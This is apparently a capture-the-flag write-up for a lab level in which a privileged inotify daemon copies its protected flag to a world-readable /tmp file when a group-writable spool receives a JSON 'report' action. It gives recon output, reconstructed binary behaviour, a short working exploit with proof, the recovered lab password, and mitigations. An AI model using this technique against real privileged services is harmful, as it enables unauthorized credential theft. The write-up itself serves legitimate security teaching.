# bonus03 — inotify spool daemon exfiltrates its own secret on a JSON "report" action

## 1. Summary

| | |
|---|---|
| **Target** | `/opt/snowcrash/bonus03/cic` — daemon run by `cic.service` as `flagbonus03` (`Type=forking`, `Restart=always`) |
| **Attack surface** | `/var/spool/cic` — `drwxrwsr-x flagbonus03:cic_grp` (group-writable, sgid); `bonus03` is in `cic_grp` |
| **Class** | Privileged daemon ingests an attacker-supplied file from a group-writable spool and, on one action, copies its own protected secret to a world-readable path |
| **Secret source** | `/home/flagbonus03/.flag` (the daemon's "asset store", read as `flagbonus03`) |
| **Credential recovered** | `mof3b3iud5c3p35bsv9aua0bj` (password for `bonus04`) |

The bonus03 README hint is:

```
CIC watches everything. Even the things you think you hid.
```

"CIC watches everything" = the daemon `inotify`-watches the spool. Drop the
right delivery and it reports back the one thing it is supposed to keep hidden.

## 2. Recon

```
$ cat ~/README
CIC watches everything. Even the things you think you hid.

$ id
uid=3003(bonus03) gid=3003(bonus03) groups=3003(bonus03),1001(levelgroup),4010(cic_grp)

$ ls -la /opt/snowcrash/bonus03/
-rwxr-x--- 1 flagbonus03 flagbonus03 17056 Jun  9  2026 cic

$ systemctl cat cic.service
...
[Service]
Type=forking
User=flagbonus03
Group=flagbonus03
ExecStart=/opt/snowcrash/bonus03/cic
Restart=always

$ ps -u flagbonus03 -o pid,cmd
    658 /opt/snowcrash/bonus03/cic           # running as flagbonus03

$ stat -c '%A %U:%G' /var/spool/cic
drwxrwsr-x flagbonus03:cic_grp               # group-writable + sgid; we're in cic_grp
```

`cic` is unreadable (`0750 flagbonus03`), but it runs as `flagbonus03` and
watches a spool directory we can write to.

## 3. What the binary is (carved from the VDI, disassembled)

```
$ objdump -T cic | awk '/UND/{print $NF}' | sort -u
chdir close dup2 fclose fgets fopen fork fread inotify_add_watch inotify_init1
mkdir open openlog read setsid __snprintf_chk strcmp strcspn strstr write ...
```

Relevant `.rodata` constants, in order:

```
/var/spool/cic
cic spool monitor active
delivery.json
%s/%s                              # dir "/" filename join
"action":"report"                  # matched with strstr (also a spaced variant)
"action": "report"
/home/flagbonus03/.flag            # "asset store"
cannot access asset store: %s
asset read failed
/tmp/cic_report                    # "staging output"
%s\n
inbound delivery received, dispatching
empty delivery payload, skipping
payload classification tier: %d
manifest processed, no action required
```

Reconstructed behaviour:

1. `mkdir`/`chdir` the spool, daemonize (`fork`/`setsid`/`dup2 /dev/null`),
   `inotify_init1` + `inotify_add_watch("/var/spool/cic", IN_CREATE|IN_CLOSE_WRITE)`.
2. On each inotify event it builds `"%s/%s"` from the watch dir and the event's
   filename and acts on the file named **`delivery.json`**.
3. It opens the payload (`cannot open delivery payload` / `empty delivery
   payload, skipping`), then **classifies** it: `strstr(payload, "\"action\":\"report\"")`
   (and the spaced form). On a match the "report" action fires.
4. The report action opens the **asset store** `/home/flagbonus03/.flag`
   (readable because the daemon is `flagbonus03`), reads the credential, and
   writes it with `"%s\n"` to the **staging output** `/tmp/cic_report`.
5. Other payloads log `manifest processed, no action required`.

## 4. The bug

A daemon running as the secret's owner takes **untrusted input from a
group-writable spool** and, for one easily-guessed action, copies its own
protected secret (`/home/flagbonus03/.flag`) to **`/tmp/cic_report`**, which it
creates `-rw-r--r--` (world-readable). The attacker never needs to read the
daemon's files directly — the daemon volunteers the secret on request.

## 5. Exploit

```bash
printf '{"action":"report"}\n' > /var/spool/cic/delivery.json   # trigger via inotify
sleep 2
cat /tmp/cic_report                                             # flag lands here
```

## 6. Proof of execution

```
$ printf '{"action":"report"}\n' > /var/spool/cic/delivery.json
$ sleep 1 ; ls -la /tmp/cic_report ; cat /tmp/cic_report
-rw-r--r-- 1 flagbonus03 flagbonus03 26 Dec 10 10:43 /tmp/cic_report
mof3b3iud5c3p35bsv9aua0bj

$ ssh -p 4242 bonus04@127.0.0.1          # password = mof3b3iud5c3p35bsv9aua0bj
bonus04@snowcrash:~$ id
uid=3004(bonus04) gid=3004(bonus04) groups=3004(bonus04),1001(levelgroup),4011(juanita_grp)
```

The report file is owned by `flagbonus03` (proof the daemon, not we, read the
asset store) yet is world-readable. Cleanup afterwards:
`rm -f /var/spool/cic/delivery.json /tmp/cic_report`.

## 7. Root cause and mitigation

- **Root cause:** trust boundary violation — a privileged daemon treats a
  group-writable spool as trusted input and has an action that exfiltrates its
  own secret to a predictable, world-readable location. The "classification"
  is a plain `strstr`, so the trigger is trivial once the binary is read.
- **Mitigation:** the spool must not be writable by the users the daemon is
  meant to protect against (root-owned `0755`, or a drop group that does not
  include `bonus03`); never write secrets to `/tmp` with default umask — use a
  private directory (`0700`) owned by the daemon; and remove any "dump the
  credential" code path. Validate and authenticate deliveries rather than
  substring-matching attacker-controlled JSON.
